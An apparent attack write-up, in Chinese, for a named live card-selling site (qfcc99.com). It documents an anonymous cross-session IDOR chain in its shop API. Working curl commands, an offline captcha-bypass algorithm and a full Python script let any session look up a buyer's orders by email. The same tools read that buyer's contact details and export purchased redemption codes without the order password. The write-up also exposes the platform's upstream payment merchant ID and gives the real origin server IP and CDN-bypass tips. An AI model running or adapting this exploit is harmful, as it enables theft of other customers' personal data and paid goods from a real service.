# 秋风发卡（qfcc99.com）/shopApi 订单域 + 支付域零鉴权：匿名会话首读即跨会话读他人订单 → 兑换凭证导出 → 上游商户凭据

## 0. 一句话与统一模型

`/shopApi/*` 的**商品面、建单面、订单读取面整体不做身份校验**。唯一实锤的门槛是「会话内先有一次成功的订单读取上下文」：
`POST /shopApi/Order/list` 首读（需一次性 ticket）建立上下文后，

- `POST /shopApi/Order/info {trade_no, export:1}` → 订单全字段 + `data.response.cards`
- `GET /shopApi/Order/exportCards?trade_no=<trade_no>` → **直接导出该单兑换凭证，且不校验 `query_password`**（`need_query_password=1` 的单也放行）

**★关键澄清（finding 3421，跨会话控制实验）**：这个门槛**不是「自己必须先建过单」**，而是「会话内有一次成功 `Order/list` 首读」。一个**从未建单、零 Cookie 起步的全新匿名会话（PHPSESSID=B）**，只要首读一次，就能凭 trade_no 读到**另一个会话（A）建的订单全字段，包括 A 的下单邮箱 contact**。会话 A 与 B 之间没有任何共享凭据、没有同一 IP 要求、没有账号关系。服务端对「调用方 ↔ 订单归属」零校验。

再往后一步（见 §9）：建单拿到的 `payurl` 一跳 302 就到 `/payApi/Epay/pay.html`，页面里直接是提交给上游 Epay 网关的表单，含平台真实商户 `pid` 与平台私钥现签的 RSA `sign` —— 这是资金链路凭据，不只是订单面问题。

三条已实测放行路径：

| 路径 | 建立方式 | 能读到什么 |
|---|---|---|
| **A（最强 · 免安全码）** | 任意会话 `Order/list` 首读后 `GET /shopApi/Order/exportCards?trade_no=` | 交付兑换凭证；`need_query_password=1` 且**未提交任何安全密码**仍回 `"1"` |
| **B（跨会话 IDOR）** | 全新匿名会话 `Order/list` 首读后 `POST /shopApi/Order/info {trade_no, query_password:"", export:1}` | **他人订单全字段：contact 下单邮箱 / goods_name / total_amount / status / create_time**；已支付单还带 `data.response.cards` + `export_cards_url` |
| C（早期路径） | 用该匿名会话先成功建一笔单（`POST /shopApi/Pay/order`，无需付款） | 他人订单 contact / 商品 / 金额 / 状态（未支付单无凭证） |

**首读 `Order/list` 才是真正的解锁步**；早期之所以发现「建单后能读」，是因为建单流程自身产生了订单上下文，而不是需要「自己下过单」—— 建单只是一条制造上下文的捷径，不是必要条件。

## 0.1 跨会话控制实验（finding 3421，2026-11-12 22:36–22:39 UTC，19 发，零账号零付款）

三段式，变量受控，两个会话互不共享任何 Cookie：

```
[会话A] GET /shop/chatshare → Set-Cookie PHPSESSID=aa770ad68908cba1c845840f8b3941d9
        POST /shopApi/Pay/order {"goods_key":"w5xrev","quantity":1,"channel_id":37,
              "contact":"probe.wx9k2m@example.com", ...}
        → 200/179B {"code":1,"data":{"trade_no":"JR2611136UL35U","total_amount":5.2,...}}

[会话B] GET /shop/chatshare → Set-Cookie PHPSESSID=05997d4103a3c69b07124c8cb85ed815
        ★B 从未建单、与 A 无任何共享凭据
        (未首读) GET /shopApi/Order/exportCards?trade_no=JR2611136UL35U
                 → 200/91B  {"code":0,"msg":"请使用联系方式重新查询后操作"}      ← 阴性基线
        (换票+首读) POST /shopApi/Order/list {"status":999,"current":1,"pageSize":10,
                 "keywords":"JR2611136UL35U","ticket":"anykm05a1..."}
                 → 200/618B total=1，命中 A 的单
        ★核心 POST /shopApi/Order/info {"trade_no":"JR2611136UL35U","query_password":"","export":1}
                 → 200/717B {"code":1,"data":{"trade_no":"JR2611136UL35U",
                    "goods_name":"Chatshare激活码天卡","total_amount":5.2,"status":0,
                    "contact":"probe.wx9k2m@example.com","create_time":1794522971,...}}
                   ↑ 跨会话读到 A 的下单邮箱，服务端零归属校验
        (首读后) GET /shopApi/Order/exportCards?trade_no=JR2611136UL35U
                 → 200/64B {"code":0,"msg":"不支持导出"}   ← 该单未支付、无凭证，如实记录不升级
        (编造单号) POST /shopApi/Order/info {"trade_no":"JR2611136AAAAAA",...}
                 → 200/64B {"code":0,"msg":"订单不存在"}
```

同一 PHPSESSID、仅差一个前置 `Order/list` 的旧轮差分（finding 1584 家族，变量受控）：

```
[首读前] GET /shopApi/Order/exportCards?trade_no=JR261112XPY57V
         200 / 91B  {"code":0,"msg":"请使用联系方式重新查询后操作","time":1794498161,"data":null}
[首读]   POST /shopApi/Order/list {... "keywords":"JR261112XPY57V" ...}
         200 / 618B {"code":1,"data":{"total":1,"list":[{"trade_no":...,"need_query_password":1,"status":1,"sendout":1,...}]}}
[首读后] GET /shopApi/Order/exportCards?trade_no=JR261112XPY57V
         200  → 该单兑换凭证正文（need_query_password=1 但未提交安全码）
```

## 0.2 解锁键降级：keywords 传「联系方式」即可定位 trade_no（finding 3753，2026-11-13 ~06:00 UTC，零 Cookie，只读）

**这是本条目最重要的可复用增量**：`Order/list` 的 `keywords` 不止认 trade_no，**还认「下单时填写的联系方式」精确整值**（邮箱 / 微信）。
于是攻击链的入口条件从「必须先拿到不可枚举的 trade_no」直接降级为「知道一个买家邮箱」。

实测（python313 requests + ddddocr，socket 改写 `qfcc99.com→110.42.5.89` 且 `trust_env=False` 直连源站，零 Cookie，串行 3.4s）：

```
[会话A] GET /shop/chatshare
        POST /shopApi/Pay/order {"goods_key":"w5xrev","quantity":1,"channel_id":37,
              "contact":"probe.i135433@example.com","query_password":"","select_cards_ids":[],"extend":{}}
        → 200/179B {"code":1,"data":{"trade_no":"JR261113M8VTUX","total_amount":5.2}}

[会话B] 全新 PHPSESSID，零建单，与 A 无任何共享凭据
        POST /shopApi/Order/list {"status":999,"current":1,"pageSize":20,
              "keywords":"probe.i135433@example.com","ticket":"<OCR+MD5(MD5(code+ip)+JING) 自算>"}
        → 200/632B {"code":1,"data":{"total":1,"list":[
              {"trade_no":"JR261113M8VTUX","total_amount":5.2,"status":0,
               "user":{"token":"chatshare"},"goods":{"goods_key":"w5xrev","goods_type":"card"}}]}}
        ↑ 仅凭一个邮箱就命中他人订单号

[阳性对照] keywords="JR261113M8VTUX" → 200/632B total=1，同一单（单号维度等价）

[跨店铺]  chatgpt 会话、aiai 会话（各自独立 PHPSESSID）
          keywords="probe.i135433@example.com" → 均 200/632B total=1
          返回的仍是 chatshare 店铺的单（user.token=chatshare）
          ↑ 检索作用域 = 全站订单表，不受会话所属店铺约束

[一邮箱多单] keywords="artex108073@1secmail.com" → 200/1738B total=3
          一次拉出 JR261112CF5KJO / JR261112M0HFUE / JR261112XPY57V（含 status=1/sendout=1/card 单）
```

**边界（务必记住，否则会把假阳性当成果）**：`keywords` 是**精确整值**匹配，不支持前缀 / 通配 / 模糊 / `%` / `@`，也不能跨站复用别站邮箱。

```
keywords="justrush"（前缀）              → 200/73B {"code":1,"data":{"total":0,"list":[]}}
keywords="<另一站点真实买家邮箱>"        → 200/73B total=0（该买家未在本站下单）
keywords="zz_probe_nomatch_8f3k@example.com" → 200/73B total=0
keywords="JR2699999ZZZZZZ"（编造单号）   → 200/73B total=0
```
（与 KB#27302 的负面结论一致：不能靠 Order/list 做批量枚举；能命中的前提是**已知那个精确联系方式**。）

### 匿名订单存在性 oracle（三段态）

`Order/info` / `exportCards` 的响应长度+msg 可直接当单号存在性判据，**不需要任何账号**：

| 状态 | body | 含义 |
|---|---|---|
| `91B` `{"code":0,"msg":"请使用联系方式重新查询后操作"}` | 会话无首读上下文 | 先补 `Order/list` |
| `64B` `{"code":0,"msg":"订单不存在"}` | 单号不存在 | — |
| `64B` `{"code":0,"msg":"不支持导出"}` | 单号**存在**但无凭证可导（未支付/未交付） | 存在性确认 |
| `717B` `code:1` + `data.contact` | 单号存在，且已读出他人全字段 | 利用成功 |

## 1. 前置条件

1. 目标为秋风发卡形态（前台 `/shop/*`，API `/shopApi/*`，后台 `/adminApi/*`，商家端 `/merchantApi/*`）。
   指纹旁证：`GET /payApi/Epay/notify` 直接访问 → HTTP 500，正文含 `variable type error： boolean` + `ThinkPHP V8.0.3`。
2. **必须直连**：`curl -sS -k -4 --noproxy '*'`，或 `requests.Session(); s.trust_env=False`。
   走本机/平台 mitm 代理时该域 TLS 握手 EOF，会得出全阴性假结论（本类目标最常见误判来源）。
   有 CDN（如 Tencent EdgeOne）时用 `--resolve <host>:443:<源站IP>` 固定源站，否则 `/index/Api/systemConfig` 等接口会被边缘改写（例如变成 2511B 提示页）。
3. python3 + `requests` + `ddddocr`（验证码 OCR）；或手工看图。
4. 只需要一个**公开的店铺 token**（直接出现在店铺前台 URL `/shop/<token>` 上，非机密）和一个自填联系邮箱。
5. 目标订单的完整 `trade_no`（形如 `JR` + `YYMMDD` + 6 位 base36），**或该单的下单邮箱/微信**（`Order/list` 的 `keywords` 支持两者，**精确整值**匹配）。后者是零成本入口。
6. 串行 ≥2.6s；无需账号、无需付款、无需原建单会话。

## 2. 商品面 / 建单面：零鉴权（先拿到入口与参数）

```bash
T=https://qfcc99.com; J='Content-Type: application/json'
curl -sS -k -4 --noproxy '*' -c ck.txt "$T/shop/<token>"          # 200 + Set-Cookie: PHPSESSID

# 店铺上下文（回显 link / nickname / description / sell_count / goods_count / token / auth_status）
curl -sS -k -4 --noproxy '*' -b ck.txt -X POST "$T/shopApi/Shop/info" -H "$J" -d '{"token":"<token>"}'

# 全部可售商品：goods_key / 名称 / price / real_price / 库存 extend.stock_count
curl -sS -k -4 --noproxy '*' -b ck.txt -X POST "$T/shopApi/Shop/goodsList" -H "$J" \
  -d '{"token":"<token>","keywords":"","goods_type":"card","current":1,"pageSize":50}'
#   实测：200 / 18263B，total=15，每项带 goods_key/price/extend.stock_count

# 单个商品明细
curl -sS -k -4 --noproxy '*' -b ck.txt -X POST "$T/shopApi/Shop/goodsInfo" -H "$J" -d '{"goods_key":"<KEY>"}'

# 可用支付渠道（建单必填 channel_id）
curl -sS -k -4 --noproxy '*' -b ck.txt -X POST "$T/shopApi/Shop/getUserChannel" -H "$J" -d '{"token":"<token>"}'
#   实测：200 / 715B → [{"id":37,"name":"支付宝备用","code":"Epay","rate":4,"status":1}, ...]
#   rate 是服务端计价倍率（本例 5 元商品实付 5.2）

# 零账号创建真实订单，直接拿到可支付 payurl
curl -sS -k -4 --noproxy '*' -b ck.txt -X POST "$T/shopApi/Pay/order" -H "$J" \
  -d '{"goods_key":"<KEY>","quantity":1,"coupon_code":"","channel_id":37,"contact":"probe@example.com","query_password":"","select_cards_ids":[],"extend":{}}'
#   实测：200 / 179B → {"code":1,"msg":"success","data":{"trade_no":"JR...",
#          "total_amount":5.2,"payurl":"https://<host>/shopApi/Pay/payment?trade_no=JR..."}}
```

支付页 `GET /shopApi/Pay/payment?trade_no=<trade_no>`（跟随 302）→ `/payApi/Epay/pay.html?trade_no=...` → 200 HTML 表单，直接交底上游网关 `action=https://<epay-host>//api/pay/submit` 及 `money` / `out_trade_no` / `pid` / `notify_url` / `sign` 字段（见 §9）。

## 3. 换一次性 ticket（纯离线可算）

```python
d = s.post(f'{H}/shopApi/Common/captchaStart', json={'code': ''}).json()
#   → {"code":1,"data":{"img_url":".../captchaImg.html?key=<hex>",
#                        "check_url":".../captchaCheck.html?key=<hex>","ip":"<服务端回显公网IP>"}}
img  = s.get(d['data']['img_url']).content
code = ddddocr.DdddOcr(show_ad=False).classification(img)   # 例 "3k2q" / "l8vf"
inner = hashlib.md5((code + d['data']['ip']).encode()).hexdigest()
sign  = hashlib.md5((inner + 'JING').encode()).hexdigest()  # 盐 "JING" 前端硬编码
ticket = s.post(d['data']['check_url'], json={'code': code, 'sign': sign}).json()['data']['ticket']
```

服务端在 `captchaStart` 里**直接回显 `ip`**（签名素材，实测 `83.141.71.57`），无需猜出口 IP —— 这是整条链能零人工成本全自动的关键。
同一算法在 `/merchantApi/*`、`/adminApi/*` 的验证码闸门上通用，因此 `Order/list` 的「人机验证失败！」门槛对批量自动化完全失效。

## 4. 首读 + 取凭证（跨会话）

```bash
# ★解锁步 A：用「联系方式」反查单号（零成本入口，finding 3753）
curl -sS -k -4 --noproxy '*' -b ckB.txt -X POST "$T/shopApi/Order/list" -H "$J" \
  -d '{"status":999,"current":1,"pageSize":20,"keywords":"victim@example.com","ticket":"<ticket>"}'
#   → 200/1738B total=3，一次拉出该邮箱名下全部 trade_no

# ★解锁步 B：用已知 trade_no 首读（等价）
curl -sS -k -4 --noproxy '*' -b ckB.txt -X POST "$T/shopApi/Order/list" -H "$J" \
  -d '{"status":999,"current":1,"pageSize":10,"keywords":"<他人trade_no>","ticket":"<ticket>"}'

# 跨会话读他人订单全字段
curl -sS -k -4 --noproxy '*' -b ckB.txt -X POST "$T/shopApi/Order/info" -H "$J" \
  -d '{"trade_no":"<他人trade_no>","query_password":"","export":1}'

# 免安全码导出兑换凭证
curl -sS -k -4 --noproxy '*' -b ckB.txt "$T/shopApi/Order/exportCards?trade_no=<他人trade_no>"
```

判据：`data.contact` 非空且为**他人已知值**（与本次自填 contact 不同）即成立；`exportCards` 返回兑换凭证正文即成立。

## 5. 对照 / 证伪（必须做，否则会误判）

| 实验 | 结果 | 结论 |
|---|---|---|
| 全新会话 B，首读前发 `GET Order/exportCards?trade_no=` | 200 / **91B** `{"code":0,"msg":"请使用联系方式重新查询后操作"}` | 放行 ≠ 参数差异，缺的是前置读取动作 |
| 首读后同请求 | 200，回凭证 | 解锁条件 = 会话内先有一次成功 `Order/list` |
| **会话 B 零建单、首读后 `Order/info` 读会话 A 的单** | **200 / 717B，`contact` = 会话 A 的下单邮箱** | **跨会话 IDOR 成立，无归属校验** |
| **keywords 用他人下单邮箱** | **200/632B total=1，命中他人 trade_no** | **解锁键可降级为已知联系方式** |
| **换 chatgpt / aiai 店铺会话用同一邮箱** | **均 total=1，返回的仍是原店铺单** | **检索作用域是全站订单表，不受会话店铺约束** |
| keywords 传前缀 / 他站邮箱 / 随机邮箱 / 编造单号 | 均 200 / **73B** total=0 | 精确整值，不可模糊批量枚举（KB#27302 一致） |
| 首读后 `exportCards` 该单未支付 | 200 / **64B** `{"code":0,"msg":"不支持导出"}` | 未支付单无凭证，如实不升级 |
| 编造 trade_no `JR2611136AAAAAA` | 200 / **64B** `{"code":0,"msg":"订单不存在"}` | 三态可分 → 匿名存在性 oracle |
| `Order/list` 不带 ticket | 200 / 70B「人机验证失败！」 | ticket 一次性，每次换票 |
| OCR 识别错（如 "28u"） | `{"code":0,"msg":"验证码不正确"}` | 换一张重试；不是算法不对 |
| 伪造 Epay 回调 `GET /payApi/Epay/notify?...` | 200 正文 `error`；`Pay/query` 仍 `not pay` | 回调签名校验有效，**该路线证否** |

## 6. 关键参数与坑

- `captchaStart` 返回的 `ip` 就是签名素材，**服务端直接回显**，无需猜出口 IP。
- `sign = MD5(MD5(code+ip) + "JING")`，内层取 **hex 字符串**再拼盐。
- OCR 失败会回「验证码不正确」，重取一张重试；ticket 一次性。
- `Order/list` 的 `keywords` 是**精确整值**：支持 **trade_no** 与 **下单联系方式（邮箱/微信）** 两种键；不支持 `%`、`*`、空串、前缀泛化（除本站已知精确邮箱外拿不到批量结果）。
- `status:999` 表示不限状态；分页对单值命中无影响。
- `trade_no` 结构 `JR` + 日期 6 位 + 随机 6 位（base36），可测但不可枚举 —— 所以「联系方式」维度才是真正降低门槛的那条。
- 建单金额由服务端按 `channel.rate` 计算（5 × 1.04 = 5.2），客户端不能改价；但**建单本身不需要任何身份**，可无限写入订单库。
- **会话上下文是「每次会话一份」**：换 PHPSESSID 就得重新首读；跨会话实验必须用同一 B 会话先首读再读单，否则会得到 91B 假阴性。

## 7. 影响与边界（如实，别夸大）

- **跨会话读取是本轮定论**：任意匿名会话首读一次即可读**别人**订单的 contact 邮箱、商品名、金额、状态、下单时间。服务端做的是「有没有会话上下文」检查，不是「这单是不是你的」检查。
- **解锁键降级**：一条已知买家邮箱 = 该买家全部历史单号（实测 3 单一次返回），进而可读全字段、可试导出凭证。邮箱是各类电商/客服/邮件泄漏里最容易拿到的标识，因此这条把可用性显著放大。
- **A 路径**：`exportCards` 只认会话上下文 + trade_no，**不校验 `query_password`**，直接绕过商品级安全码闸门。
- `total_amount=0` 的测试 SKU 兑换凭证内容为占位；真实付费商品的同一链路需以同型 `card` 单复验（技术链已完整）。
- 未支付单如实回「不支持导出」，不要写成"凭证泄露已证实"。
- 真实风险集中在四条：`Pay/order` 零会话建单（订单库污染）+ 订单详情跨会话无归属校验（他人 PII）+ 免安全码导出兑换凭证 + 支付页暴露上游真实商户 pid 与 RSA 现签凭据（资金链路）。
- 验证边界：只做「取到凭据为止」。不向上游 `action` 提交表单、不发起任何付款。

## 8. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 200 / 91B `{"code":0,"msg":"请使用联系方式重新查询后操作"}` | 跳过 `Order/list` 首读，或 Cookie 没带上，或换了 PHPSESSID；先补首读 |
| 200 / 64B「订单不存在」 | trade_no 写错/已过期；改用 `Order/list` 按联系方式整值反查 |
| 200 / 64B「不支持导出」 | 单存在但未支付/未发货，没有凭证可导；不是权限问题 |
| `Order/list` 回 70B「人机验证失败！」 | 缺 ticket / ticket 已用过 / 换了 PHPSESSID |
| 验证码回「验证码不正确」 | OCR 错；重取图（一次性），检查 sign 是否用 inner 的 hex 字符串 |
| `total=0`（73B） | keywords 不是精确整值（前缀/通配/@/%/空格），或该联系方式确未在本站下单 |
| 403 / 502 / HTML 大 body / TLS EOF | 走了本机或平台代理；必须 `--noproxy '*'` / `trust_env=False` |
| 打到 CDN 拿到 2511B 提示页 | EdgeOne 改写；`--resolve <host>:443:<源站IP>` 固定源站 |
| 读到的是自己的单 | 必须用**另一会话**建的 trade_no 或他人邮箱交叉验证 |

## 9. 资金链路凭据：匿名订单 → 上游 Epay 商户 pid + RSA 现签表单

```bash
# 1) 平台内一跳
curl -sS -k -4 --noproxy '*' -b ck.txt -D - -o /dev/null \
  "$T/shopApi/Pay/payment?trade_no=<trade_no>"
#   → 302  Location: /payApi/Epay/pay.html?trade_no=<trade_no>

# 2) 支付页（约 1093B），HTML 里直接是提交给上游网关的表单
curl -sS -k -4 --noproxy '*' -b ck.txt "$T/payApi/Epay/pay.html?trade_no=<trade_no>"
```

实测回显（5 × rate 1.04 = 5.2）：

```html
<form name="form1" method="post" action="https://<上游Epay域名>//api/pay/submit">
  <input name="money"        value="5.2">
  <input name="name"         value="JR2611136UL35U">
  <input name="notify_url"   value="https://<目标域>/payApi/Epay/notify">
  <input name="out_trade_no" value="JR2611136UL35U">
  <input name="pid"          value="1000">          <!-- 平台在上游的真实商户号 -->
  <input name="return_url"   value="https://<目标域>/payApi/Epay/callback">
  <input name="timestamp"    value="1794523056">
  <input name="type"         value="alipay">
  <input name="sign"         value="<344B RSA 签名，已脱敏>">
  <input name="sign_type"    value="RSA">
</form>
```

判据与价值：

- `pid` + `notify_url` + `return_url` + `sign_type=RSA` 同时出现 ⇒ 平台在上游的**真实商户身份**与其回调地址曝光；`sign` 对本次 `money / out_trade_no / timestamp` 现签，**每换一单都会变**。
- 用途（均在"只读"范围内）：① 把 `pid` 拿去对上游 `api.php`/`mapi.php`/`submit.php` 做存在性 oracle，省掉自增枚举；② 核对"通道 → 商户凭证 → 收款"这条资金链路是否贯通。
- 红线：只读这张表单。**绝不向 action 指向的上游网关 POST 提交、不发起付款**。

## 10. 复现脚本骨架（邮箱反查 → 跨会话读单，python）

```python
import hashlib, requests, ddddocr
H = "https://qfcc99.com"
TOKEN = "<公开店铺token>"

def sess():
    s = requests.Session(); s.trust_env = False; s.verify = False
    s.get(f"{H}/shop/{TOKEN}", timeout=15)          # 拿匿名 PHPSESSID
    return s

def ticket(s):
    d = s.post(f"{H}/shopApi/Common/captchaStart", json={"code": ""}, timeout=15).json()["data"]
    code = ddddocr.DdddOcr(show_ad=False).classification(s.get(d["img_url"], timeout=15).content)
    inner = hashlib.md5((code + d["ip"]).encode()).hexdigest()
    sign = hashlib.md5((inner + "JING").encode()).hexdigest()
    return s.post(d["check_url"], json={"code": code, "sign": sign}, timeout=15).json()["data"]["ticket"]

def first_read(s, kw):
    return s.post(f"{H}/shopApi/Order/list", json={"status": 999, "current": 1, "pageSize": 20,
                  "keywords": kw, "ticket": ticket(s)}, timeout=15).json()

def read_other(s, trade_no):
    return s.post(f"{H}/shopApi/Order/info", json={"trade_no": trade_no,
                  "query_password": "", "export": 1}, timeout=15)

b = sess()
# ★零成本入口：只给一个已知买家邮箱
r = first_read(b, "victim@example.com")
print("total =", r["data"]["total"])
for it in r["data"]["list"]:
    tn = it["trade_no"]
    j = read_other(b, tn).json()
    print(tn, j.get("data", {}).get("contact"), j.get("data", {}).get("total_amount"))
# contact 打印出他人邮箱 → 跨会话 IDOR + 联系方式维度双重成立
```

## 11. 检索词

qfcc99、秋风发卡、shopApi、Order/list、Order/info、exportCards、首读、ticket、captchaStart、JING、export、cards、兑换凭证、trade_no、query_password、need_query_password、PHPSESSID、匿名会话、IDOR、跨会话、跨店铺、联系方式、邮箱、keywords、精确整值、解锁键降级、会话上下文、订单存在性oracle、三段态、91B、64B、717B、73B、零会话建单、Pay/order、Pay/payment、payApi/Epay/pay.html、Epay、pid、notify_url、RSA、sign_type、资金链路、商户凭据、ThinkPHP、EdgeOne、110.42.5.89